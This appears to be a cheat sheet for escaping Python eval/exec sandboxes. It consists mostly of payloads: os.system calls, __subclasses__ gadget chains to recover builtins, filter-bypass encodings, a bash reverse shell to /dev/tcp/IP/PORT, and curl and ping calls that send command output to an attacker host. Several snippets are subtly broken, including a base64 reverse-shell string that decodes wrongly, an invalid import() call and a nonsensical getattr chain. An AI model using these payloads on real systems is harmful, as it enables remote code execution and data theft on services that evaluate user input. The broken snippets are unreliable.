# A Comprehensive Guide to Escaping Python Jails

## Escape Decision Tree

```
The input is being evaluated via eval/exec.
├── Can it be imported?
│   ├── Can → __import__('os').system('id')
│ └── Cannot → searching for builtins
├── Can __builtins__ be accessed?
│ ├── Can → Use `__builtins__` to find available functions
│ └── Cannot → Find another citation chain
├── Has filtering been applied?
│ ├── Filter underlines → Find functions without underlines
│   ├── Filter quotes → Use StringIO/chr()
│   └── Filter square brackets → Use `.format()` or `getattr()`
└── Character limit?
    ├── Only letters → Use `chr()` to construct any character.
    ├── Length limitation → short payload
    └── Only digits allowed → Complex encoding
```

## Basic Escape Chain

### 1. Execute commands directly
```python
__import__('os').system('id')
__import__('os').popen('id').read()
eval("__import__('os').system('id')")
exec("__import__('os').system('id')")
```

### 2. Via builtins
```python
__builtins__.__dict__['__import__']('os').system('id')
getattr(getattr(__builtins__, '__im' + 'port__'), 'os').system('id')
```

### 3. Via `func_globals`
```python
().__class__.__bases__[0].__subclasses__()[59].__init__.__globals__['__builtins__']['__import__']('os').system('id')
```

### 4. Using type
```python
type(type(os))
(type.__subclasses__())
```

### 5. Through Warning/Exception
```python
().__class__.__bases__[0].__subclasses__()[59].__init__.__globals__['__builtins__']['eval']("__import__('os').system('id')")
```

## Common Subclass Indices (use `print` to find indices)

```python
# List all available subclasses.
print([c.__name__ for c in __builtins__.__dict__.values() if type(c).__name__ == 'type'])

# or iterate through the list to find a specific class
for i, c in enumerate([].__class__.__base__.__subclasses__()):
    print(i, c.__name__)
```

## Common Gadgets

| Class Name | Index | Purpose |
|------|------|------|
| `catch_warnings` | ~59 | Obtain `__builtins__` |
| `_io._IOBase` | ~80 | File operations |
| `Popen` | ~200+ | Command execution |
| `subprocess.Popen` | Dynamic | Command Execution |

## Bypassing Filtering

### Underlines are filtered out
```python
getattr(getattr(__builtins__, '\x5f\x5fclass\x5f\x5f'), '\x5f\x5f\x5fimport\x5f\x5f')('os').system('id')

# or use the request object (in Flask)
request.environ['werkzeug.server.shutdown']
```

### Quotation marks have been filtered out
```python
chr(95)*2  # '__'
# or use StringIO
import('so'[::-1], fromlist=['os']).system('id')
```

### Square brackets are filtered out.
```python
getattr(__import__('os'), 'system')('id')
# Use `.__getattribute__` instead of `getattr`
```

### The digits have been filtered out
```python
# Constructing numbers using True/False values
True.__class__.__base__.__subclasses__()[59].__init__.__globals__['__builtins__']
# True = 1, False = 0
```

### Length Limitations
```python
# The shortest rebound shell
__import__('os').system('bash -i >& /dev/tcp/IP/PORT 0>&1')

# or base64 decode and execute
__import__('base64').b64decode('bWFzaCAtaSA+JiAvZGV2L3RjcC9JUC9QT1JUIDAmPnxkZXYvdGNwL0lQL1BPUlQK').decode()
```

## Common Filter Bypass Character Sets

| Bypass Method | Applicable Characters |
|---------|---------|
| `chr` | All visible characters |
| `hex` / `oct` | Digital Construction |
| `[::-1]` Reverse | `so"[::-1]` = `os` |
| `+` Splicing | `'os'[0]+'stem'` |
| Variable Assignment | `c='o'+'s';__import__(c)` |

## Non-echo Detection
```python
# If the command execution produces no output, verify it using the following method:
__import__('os').system('curl http://attacker/?$(id)')
__import__('os').system('ping -c1 attacker.com')
```
